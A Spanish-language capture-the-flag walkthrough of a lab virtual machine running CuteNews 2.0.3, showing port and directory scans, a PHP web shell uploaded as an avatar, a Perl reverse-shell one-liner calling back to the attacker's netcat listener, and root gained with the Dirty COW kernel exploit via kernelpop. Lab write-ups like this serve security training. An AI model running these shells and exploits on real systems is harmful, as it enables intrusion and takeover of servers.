Con un primer escaneo de puertos vemos que solo tiene abierto el puerto 80:

	root@kali:~# nmap -A 172.31.255.110
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-12-28 22:53 CET
	Nmap scan report for 172.31.255.110
	Host is up (0.00073s latency).
	Not shown: 999 closed ports
	PORT   STATE SERVICE VERSION
	80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
	|_http-server-header: Apache/2.4.7 (Ubuntu)
	|_http-title: Please Login / CuteNews
	MAC Address: 08:00:27:60:21:5C (Oracle VirtualBox virtual NIC)
	Device type: general purpose                                                
	Running: Linux 3.X|4.X                                                      
	OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4             
	OS details: Linux 3.2 - 4.9                                                 
	Network Distance: 1 hop                                                     
		                                                                    
	TRACEROUTE                                                                  
	HOP RTT     ADDRESS                                                         
	1   0.73 ms 172.31.255.110                                                  
		                                                                    
	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .                                                   
	Nmap done: 1 IP address (1 host up) scanned in 8.33 seconds                 

	root@kali:/tmp# nmap -p- 172.31.255.110
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-12-28 22:53 CET
	Nmap scan report for 172.31.255.110
	Host is up (0.00011s latency).
	Not shown: 65534 closed ports
	PORT   STATE SERVICE
	80/tcp open  http
	MAC Address: 08:00:27:60:21:5C (Oracle VirtualBox virtual NIC)

	Nmap done: 1 IP address (1 host up) scanned in 4.44 seconds

Con nikto:

	root@kali:/tmp# nikto --host 172.31.255.110
	- Nikto v2.1.6
	---------------------------------------------------------------------------
	+ Target IP:          172.31.255.110
	+ Target Hostname:    172.31.255.110
	+ Target Port:        80
	+ Start Time:         2018-12-28 22:54:06 (GMT1)
	---------------------------------------------------------------------------
	+ Server: Apache/2.4.7 (Ubuntu)
	+ Retrieved x-powered-by header: PHP/5.5.9-1ubuntu4.6
	+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
	+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
	+ Cookie CUTENEWS_SESSION created without the httponly flag
	+ No CGI Directories found (use '-C all' to force check all possible dirs)
	+ Apache/2.4.7 appears to be outdated (current is at least Apache/2.4.12). Apache 2.0.65 (final release) and 2.2.29 are also current.
	+ Server leaks inodes via ETags, header found with file /favicon.ico, fields: 0x47e 0x4ec3e1d077c80 
	+ Web Server returns a valid response with junk HTTP methods, this may cause false positives.
	+ OSVDB-3268: /docs/: Directory indexing found.
	+ OSVDB-3092: /LICENSE.txt: License file found may identify site software.
	+ OSVDB-3233: /icons/README: Apache default file found.
	+ 7536 requests: 0 error(s) and 10 item(s) reported on remote host
	+ End Time:           2018-12-28 22:54:19 (GMT1) (13 seconds)
	---------------------------------------------------------------------------
	+ 1 host(s) tested

Hacemos un rastreo de los posibles directorios:

	root@kali:/usr/local/src/Osmedeus# ./osmedeus.py -m dir -t http://172.31.255.110


	[22:54:30] 301 -  314B  - /core  ->  http://172.31.255.110/core/
	[22:54:31] 200 -    1KB - /docs/
	[22:54:31] 301 -  314B  - /docs  ->  http://172.31.255.110/docs/
	[22:54:31] 200 -   12KB - /example.php
	[22:54:31] 200 -    1KB - /favicon.ico
	[22:54:32] 200 -    2KB - /index.php
	[22:54:32] 200 -    2KB - /index.php/login/
	[22:54:33] 200 -    3KB - /LICENSE.txt
	[22:54:36] 200 -    2KB - /README.md
	[22:54:36] 403 -  295B  - /server-status/
	[22:54:36] 403 -  294B  - /server-status
	[22:54:37] 301 -  315B  - /skins  ->  http://172.31.255.110/skins/
	[22:54:38] 301 -  317B  - /uploads  ->  http://172.31.255.110/uploads/
	[22:54:38] 200 -  744B  - /uploads/


	    Interesting extension files: changecats.php, main.php
	[200] http://172.31.255.110/skins/base/dashboard/  (Index Of)
	    Interesting extension files: archives.php, backups.php, category.php, comments.php, general.php, group.php, intwiz.php, ipban.php, locale.php, logs.php, morefields.php, personal.php, replace.php, script.php, selfchk.php, sysconf.php, template.php, users.php, widgets.php


Encontramos que utiliza CuteNews y en la versión 2.0.3:

	http://172.31.255.110/docs/release.html
	CuteNews 2.0.3 release notes.

Creamos una nueva cuenta:

	http://172.31.255.110/?register

Accedemos a la siguiente url:

	http://172.31.255.110/index.php?mod=main&opt=personal

Desde el directorio uploads vemos como se ha subido la shell:

	http://172.31.255.110/uploads/
	￼Name	Last modified	Size	Description
	Parent Directory	 	-	 
	avatar_test_shell02.php	2018-12-28 17:20	15K	 
	Apache/2.4.7 (Ubuntu) Server at 172.31.255.110 Port 80

Abrimos la shell:

	http://172.31.255.110/uploads/avatar_test_shell02.php

El servidor SSH no se encuentra instalado:

	p0wny@shell:…/html/uploads# dpkg -l | grep ssh
	ii  openssh-client                      1:6.6p1-2ubuntu2                 i386         secure shell (SSH) client, for secure access to remote machines

Tenemos un mysql escuchando en localhost:

	p0wny@shell:…/html/uploads# netstat -nltp
	(No info could be read for "-p": geteuid()=33 but you should be root.)
	Active Internet connections (only servers)
	Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
	tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -
	tcp6       0      0 :::80                   :::*                    LISTEN      -

Buscamos archivos que pudieran tener configurado el SUID:

	p0wny@shell:…/html/uploads# find / -perm -u=s -type f 2>/dev/null
	/usr/sbin/pppd
	/usr/sbin/uuidd
	/usr/lib/policykit-1/polkit-agent-helper-1
	/usr/lib/pt_chown
	/usr/lib/openssh/ssh-keysign
	/usr/lib/eject/dmcrypt-get-device
	/usr/lib/dbus-1.0/dbus-daemon-launch-helper
	/usr/bin/newgrp
	/usr/bin/chfn
	/usr/bin/chsh
	/usr/bin/sudo
	/usr/bin/pkexec
	/usr/bin/gpasswd
	/usr/bin/traceroute6.iputils
	/usr/bin/mtr
	/usr/bin/at
	/usr/bin/passwd
	/bin/fusermount
	/bin/su
	/bin/ping6
	/bin/ping
	/bin/mount
	/bin/umount

Vamos a abrir una reverse shell:

* Máquina atacante:

	root@kali:/usr/local/src/Osmedeus# nc -vlp 8080
	listening on [any] 8080 ...

* Máquina víctima:

	perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"172.31.255.129:8080");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'

Ahora veremos que en nuestra máquina Kali se ha abierto una shell en la sesión de netcat:

	root@kali:/usr/local/src/Osmedeus# nc -vlp 8080
	listening on [any] 8080 ...
	172.31.255.110: inverse host lookup failed: Unknown host
	connect to [172.31.255.129] from (UNKNOWN) [172.31.255.110] 58331
	ls
	pwd
	/home/bull
	python -c 'import pty;pty.spawn("/bin/bash")'
	www-data@simple:/home/bull$ 

Vamos a comprobar si podemos escalar privilegios utilizando alguna vulnerabilidad de kernel:

	www-data@simple:/tmp$ wget https://github.com/spencerdodd/kernelpop/archive/master.zip
	2018-12-28 18:10:24 (1.40 MB/s) - 'master.zip' saved [960530]
	www-data@simple:/tmp$ unzip master.zip

Ejecutamos sin ningun parametro para comprobar que exploit podríamos ejecutar:

	www-data@simple:/tmp/kernelpop-master$  python kernelpop.py
	 python kernelpop.py

	##########################
	#  welcome to kernelpop  #
	#                        #
	# let's pop some kernels #
	##########################

	[*] grabbing distro version and release from underlying OS (linuxubuntu14)
	[*] grabbing kernel version from 'uname -a'
	[!] could only get the kernel base...may not have accurate matches
	[+] kernel (Linux simple 3.16.0-30-generic #40~14.04.1-Ubuntu SMP Thu Jan 15 17:45:15 UTC 2015 i686 i686 i686 GNU/Linux) identified as:
	[base]
		type:                   linux
		distro:                 linuxubuntu14
		version:                3.16.0-30
		architecture:           i686
	[!] no specific distro kernel discovered...likelihood of false positives is high
	[*] matching kernel to known exploits
	[+] discovered 10 possible exploits !
		[[ base linux kernel vulnerable ]]
		        CVE20177308     `packet_set_ring` in net/packet/af_packet.c can gain privileges via crafted system calls.
		        CVE20151328_32  overlayfs implementation in linux kernel does not properly check file-create permissions
		        CVE20162384     Double free vulnerability in the `snd_usbmidi_create` (requires physical proximity)
		        CVE20165195_32  Dirty COW race condition root priv esc for 32 bit
		        CVE20165195_32_poke     Dirty COW race condition root priv esc for 32 bit (poke variant)

Ejecutamos el CVE20165195_32:

	python kernelpop.py -e CVE20165195_32

	##########################
	#  welcome to kernelpop  #
	#                        #
	# let's pop some kernels #
	##########################

	[*] attempting to perform exploitation with exploit CVE20165195_32
		[*] stabilizing exploit:
		        `echo 0 > /proc/sys/vm/dirty_writeback_centisecs`
	Would you like to run exploit CVE20165195_32 on this system? (y/n): y
	y
		[*] writing the exploit source to disk (/tmp/CVE20165195_32.c)
		[*] compiling exploit CVE20165195_32 to /tmp/CVE20165195_32
		[*] gcc /tmp/CVE20165195_32.c -o /tmp/CVE20165195_32 -pthread
		[+] compilation successful!
		[*] performing exploitation of CVE20165195_32
	DirtyCow root privilege escalation
	Backing up /usr/bin/passwd to /tmp/bak
	Size of binary: 45420
	Racing, this may take a while..
	thread stopped
	thread stopped
	/usr/bin/passwd overwritten
	Popping root shell.
	Don't forget to restore /tmp/bak
	root@simple:/tmp/kernelpop-master# 

	root@simple:/tmp/kernelpop-master# id
	id
	uid=0(root) gid=33(www-data) groups=0(root),33(www-data)
	root@simple:/tmp/kernelpop-master# 

Inmediatamente después ejecutamos el siguiente comando para estabilizar el sistema:

	# echo 0 > /proc/sys/vm/dirty_writeback_centisecs

Ahora ya podemos acceder al directorio root y listar la bandera:

	root@simple:/root# cat flag.txt
	cat flag.txt
	U wyn teh Interwebs!!1eleven11!!1!
	Hack the planet!